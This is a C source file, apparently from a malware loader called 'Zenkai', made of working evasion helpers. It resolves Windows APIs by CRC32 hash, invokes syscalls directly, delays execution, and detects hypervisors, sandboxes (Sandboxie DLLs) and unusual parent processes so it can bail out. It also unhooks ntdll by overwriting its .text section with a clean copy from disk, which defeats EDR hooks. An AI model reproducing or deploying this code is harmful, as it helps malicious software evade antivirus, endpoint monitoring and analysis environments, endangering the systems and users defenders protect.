#include "Common.h"
#include <stdio.h>

void SecureZero(void* p, size_t n)
{
    volatile unsigned char* v = (volatile unsigned char*)p;
    while (n--) *v++ = 0;
}

// Returns the running image's native path from PEB->ProcessParameters->ImagePathName
// (e.g. "\\??\\C:\\dir\\loader.exe"). This is the exact path the OS loader used,
// so it is always valid to hand back to NtCreateUserProcess.
// DOS full path of a module (NULL = the main EXE) via hashed GetModuleFileNameW.
// Used by the DLL to find its own path (PEB ImagePathName points at the host EXE).
BOOL ZenkaiGetModulePath(HMODULE hModule, PWSTR pwszOut, SIZE_T sOutChars)
{
    HMODULE hK32 = NULL;
    FARPROC pGetModuleFileNameW = NULL;
    DWORD   dwLen = 0;

    if (!pwszOut || !sOutChars) return FALSE;

    hK32 = GetModuleHandleH(CRC32B_KERNEL32DLL);
    if (!hK32) return FALSE;

    pGetModuleFileNameW = GetProcAddressH(hK32, CRC32B_GETMODULEFILENAMEW);
    if (!pGetModuleFileNameW) return FALSE;

    dwLen = ((DWORD(WINAPI*)(HMODULE, LPWSTR, DWORD))pGetModuleFileNameW)(hModule, pwszOut, (DWORD)sOutChars);
    if (!dwLen || dwLen >= sOutChars) return FALSE;

    return TRUE;
}

BOOL ZenkaiGetImagePath(PWSTR pwszOut, SIZE_T sOutChars)
{
    PPEB                          pPeb    = NtCurrentPeb();
    PRTL_USER_PROCESS_PARAMETERS  pParams = NULL;
    SIZE_T                        sChars  = 0;

    if (!pPeb || !pwszOut || !sOutChars) return FALSE;

    pParams = pPeb->ProcessParameters;
    if (!pParams) return FALSE;
    if (!pParams->ImagePathName.Buffer || !pParams->ImagePathName.Length) return FALSE;

    sChars = pParams->ImagePathName.Length / sizeof(WCHAR);
    if (sChars >= sOutChars) return FALSE;

    memcpy(pwszOut, pParams->ImagePathName.Buffer, pParams->ImagePathName.Length);
    pwszOut[sChars] = L'\0';

    // Normalize to a native path. Some Windows builds store ImagePathName in
    // DOS form (C:\...) without a leading backslash; the object manager then
    // rejects it with STATUS_OBJECT_PATH_SYNTAX_BAD. A native path must start
    // with '\' (\??\C:\... or \Device\...).
    if (pwszOut[0] != L'\\')
    {
        if (sChars + 4 >= sOutChars) return FALSE;
        memmove(pwszOut + 4, pwszOut, (sChars + 1) * sizeof(WCHAR));
        pwszOut[0] = L'\\'; pwszOut[1] = L'?'; pwszOut[2] = L'?'; pwszOut[3] = L'\\';
    }

    return TRUE;
}

void ZenkaiSleep(void)
{
#if ZENKAI_SLEEP_MS > 0
    LARGE_INTEGER li;
    li.QuadPart = -((LONGLONG)ZENKAI_SLEEP_MS * 10000LL);
    INITIALIZE_SYSCALL(g_Syscalls.ntDelayExecution);
    (VOID)INVOKE_SYSCALL((ULONG_PTR)FALSE, &li);
#endif
}

static BOOL ZenkaiCheckHypervisor(void)
{
    unsigned int ecx = 0;
    __asm__ __volatile__("cpuid" : "=c"(ecx) : "a"(1) : "ebx", "edx");
    return (ecx & (1u << 31)) ? FALSE : TRUE; // FALSE = hypervisor bit set
}

static BOOL ZenkaiCheckParentProcess(void)
{
    PROCESS_BASIC_INFORMATION pbi = { 0 };
    ULONG    uRet = 0;
    NTSTATUS st;
    INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationProcess);
    st = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), (ULONG_PTR)ProcessBasicInformation, &pbi, (ULONG_PTR)sizeof(pbi), &uRet);
    if (!NT_SUCCESS(st)) return FALSE;
    return (pbi.InheritedFromUniqueProcessId != 0) ? TRUE : FALSE;
}

static BOOL ZenkaiCheckSandbox(void)
{
    // Registry-free: scan our own PEB module list for known sandbox DLLs.
    if (GetModuleHandleH(0x6FEC47C1)) return FALSE; // SbieDll.dll / sbiedll.dll
    if (GetModuleHandleH(0x049A4A30)) return FALSE; // vmcheck.dll
    return TRUE;
}

BOOL ZenkaiRunHelpers(void)
{
#if ZENKAI_ANTIVM
    if (!ZenkaiCheckHypervisor()) return FALSE;
#endif
#if ZENKAI_PARENT_CHECK
    if (!ZenkaiCheckParentProcess()) return FALSE;
#endif
#if ZENKAI_ANTISANDBOX
    if (!ZenkaiCheckSandbox()) return FALSE;
#endif
    return TRUE;
}

BOOL ZenkaiUnhookNtdll(void)
{
    HMODULE hNtdll = GetModuleHandleH(CRC32B_NTDLLDLL);
    WCHAR   wszPath[MAX_PATH] = { 0 };
    PBYTE   pFile = NULL;
    FILE*   fp = NULL;
    IMAGE_DOS_HEADER*    pDos = NULL;
    IMAGE_NT_HEADERS*    pNt  = NULL;
    IMAGE_SECTION_HEADER* pSec = NULL;
    ULONG   i = 0, dwRaw = 0, dwRva = 0, dwSize = 0, uOld = 0;
    PVOID   pVa = NULL;
    SIZE_T  sSize = 0;
    long    lSize = 0;
    BOOL    bOk = FALSE;

    if (!hNtdll || !GetModuleInfoFromHandle(hNtdll, NULL, wszPath)) return FALSE;

    if (!(fp = _wfopen(wszPath, L"rb"))) return FALSE;
    if (fseek(fp, 0, SEEK_END) != 0) goto _DONE;
    lSize = ftell(fp);
    if (lSize <= 0) goto _DONE;
    if (fseek(fp, 0, SEEK_SET) != 0) goto _DONE;
    if (!(pFile = (PBYTE)malloc((size_t)lSize))) goto _DONE;
    if (fread(pFile, 1, (size_t)lSize, fp) != (size_t)lSize) goto _DONE;

    pDos = (IMAGE_DOS_HEADER*)pFile;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) goto _DONE;
    pNt = (IMAGE_NT_HEADERS*)(pFile + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) goto _DONE;

    pSec = IMAGE_FIRST_SECTION(pNt);
    for (i = 0; i < pNt->FileHeader.NumberOfSections; i++)
    {
        if (memcmp(pSec[i].Name, ".text", 5) != 0) continue;

        dwRva  = pSec[i].VirtualAddress;
        dwSize = pSec[i].Misc.VirtualSize;
        dwRaw  = pSec[i].PointerToRawData;

        pVa   = (PVOID)((ULONG_PTR)hNtdll + dwRva);
        sSize = dwSize;

        // RW -> copy fresh bytes -> RX. Never RWX.
        INITIALIZE_SYSCALL(g_Syscalls.ntProtectVirtualMemory);
        if (!NT_SUCCESS((NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), &pVa, &sSize, PAGE_READWRITE, &uOld)))
            goto _DONE;
        memcpy((PVOID)((ULONG_PTR)hNtdll + dwRva), pFile + dwRaw, dwSize);
        pVa   = (PVOID)((ULONG_PTR)hNtdll + dwRva);
        sSize = dwSize;
        INITIALIZE_SYSCALL(g_Syscalls.ntProtectVirtualMemory);
        (VOID)INVOKE_SYSCALL(NtCurrentProcess(), &pVa, &sSize, PAGE_EXECUTE_READ, &uOld);
        bOk = TRUE;
        break;
    }

_DONE:
    if (pFile) free(pFile);
    if (fp) fclose(fp);
    return bOk;
}
